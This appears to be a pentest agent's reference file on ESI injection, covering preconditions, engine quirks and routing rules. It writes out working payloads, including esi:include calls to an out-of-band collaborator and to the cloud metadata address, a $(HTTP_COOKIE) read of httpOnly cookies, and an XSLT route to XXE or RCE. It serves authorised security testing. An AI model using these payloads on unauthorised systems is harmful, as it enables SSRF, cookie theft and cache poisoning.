# ESI (Edge-Side Includes) injection — techniques reference

ESI is a small XML-based markup language that surrogate/edge caches parse in a response to assemble it from
fragments at the edge. If attacker input is reflected into a response that an ESI-capable surrogate then
processes, the attacker's `<esi:…>` tags are executed by the edge — a server-side-includes-style injection
one hop in front of the origin. This is the detection + routing playbook; keep every primitive benign.

## 0. Preconditions (confirm before claiming anything)
1. A surrogate/edge cache is in path — CDN banner, `Via`, `X-Cache`/`Age`, `X-Served-By`, `X-Cache-Hits`.
2. The surrogate processes ESI for this response — the decisive capability signal is a response header
   `Surrogate-Control: content="ESI/1.0"`. Some edges enable ESI only when the ORIGIN opts in with that
   header, or when the request carries `Surrogate-Capability: <device-token>="ESI/1.0"`; test both.
3. An input is reflected into that ESI-processed response.

Reflection WITHOUT the surrogate parsing the tag is not ESI injection — it is at most reflected XSS.

## 1. Benign confirmation primitives (prove the engine PARSED the tag)
Pick the least-impactful primitive that proves parsing. Always cache-buster-scope the request.

- **Variable substitution (preferred, lowest impact).** The engine resolves ESI variables the origin would
  not:
  - `<esi:vars>$(HTTP_HOST)</esi:vars>`  -> served body shows the edge-computed host
  - `<esi:vars>$(QUERY_STRING{cb})</esi:vars>`  -> echoes the value of your cache-buster param
  - `<esi:vars>$(HTTP_USER_AGENT)</esi:vars>`  -> echoes the UA the edge saw
  A value appearing that the origin never emitted = parse proof. (`$(HTTP_COOKIE)` also proves httpOnly
  cookie READ — but prefer a non-sensitive variable for the pure parse proof and route the cookie-theft
  impact to `xss-*`.)
- **Tag consumption / strip.** Inject an ESI block AND an inert control tag in the same reflected value:
  `<esi:comment text="rs-nonce"/><b>rs-nonce</b>` or `<esi:remove>rs-nonce</esi:remove><b>rs-nonce</b>`.
  If the served body keeps `<b>rs-nonce</b>` but the `<esi:…>` block is gone, the edge consumed the ESI
  markup = parse proof.
- **Include OOB (also the SSRF primitive).** `<esi:include src="//<oob-collaborator>/esi-<nonce>"/>`.
  An attributable callback FROM the surrogate egress proves both parsing AND a server-side fetch. Requires
  `scope.yaml` `oob.collaborator`. This is SSRF via ESI -> route the SSRF impact to `ssrf-*`.

## 2. Causality control (rule out coincidence)
Break the ESI token and re-send: `<esiX:vars>$(HTTP_HOST)</esiX:vars>`. The variable must STOP resolving /
the tag must STOP being stripped. If the behaviour is identical with a broken token, it is not ESI.

## 3. Impact sinks — OWN the parse proof, ROUTE the detonation
This agent owns "the surrogate parsed attacker ESI". Hand each concrete impact to its owning class and
append it to the re-convergence inbox; never double-claim the downstream severity here.

| ESI primitive | Impact | Route to |
|---|---|---|
| `<esi:include src="http://169.254.169.254/…">` / internal host | SSRF (incl. cloud metadata) | `ssrf-inband` / `ssrf-blind` / `ssrf-cloud` |
| `<esi:vars>$(HTTP_COOKIE)</esi:vars>` into HTML; or `<esi:include>` of an attacker HTML fragment | httpOnly-cookie read / stored-or-reflected XSS (bypasses many XSS filters since the payload is added at the edge, post-origin-sanitization) | `xss-reflected` / `xss-stored` |
| ESI-processed fragment served to other users from cache | cross-user cache poisoning | `cache-poisoning` |
| `<esi:include src="…" dca="xslt" stylesheet="…">` (Akamai + XSLT-capable engines) | XXE / SSRF / in some engines RCE via a malicious XSLT | `xxe-blind` / `xxe-inband` (+ exploit note) |

## 4. Engine quirks (fingerprint -> what is even possible)
- **Varnish (open-source):** ESI is opt-in (`beresp.do_esi`), supports `<esi:include>` and `<esi:remove>`
  but NOT `<esi:vars>` or variables by default -> use the include/strip primitives, not vars.
- **Akamai (Edge/Ghost):** full ESI incl. `<esi:vars>`, `<esi:include>`, `<esi:assign>`, and `dca="xslt"`
  (the XSLT/XXE/RCE surface). Richest attack surface.
- **Fastly:** ESI subset; `<esi:include>`/`<esi:remove>`/`<esi:comment>`; vars limited.
- **Squid-ESI, Oracle Traffic Server / WebLogic, F5, Node `esi`/`nodesi`, Symfony/Sylius (FOSHttpCache):**
  support varies — always confirm with a primitive, never assume from the banner.
- **Blind by default:** many edges enable ESI only when the origin sets `Surrogate-Control`. A missing
  header does NOT prove ESI is off if the origin reflects your input into a `Surrogate-Control`-bearing
  response elsewhere.

## 5. Hygiene (see SKILL.md Safety + roe-gate.md)
Benign primitives only (nonce var / collaborator callback). Cache-buster-scope every probe so an
ESI-processed fragment is never cached onto the real page. Approval before any include that reaches an
internal target or any shared-cache impact. Short-TTL / purge; record in `cleanup.md`.

## De-dup
- Literal `<esi:…>` reflected as text with no parsing -> `xss-*`, not ESI.
- Unkeyed-input cross-user cache hit with no ESI tag -> `cache-poisoning`.
- CR/LF into a response header -> `crlf-injection`.
- The ESI finding is the PARSE proof; its SSRF/XSS/XXE detonation lives in that class's findings.
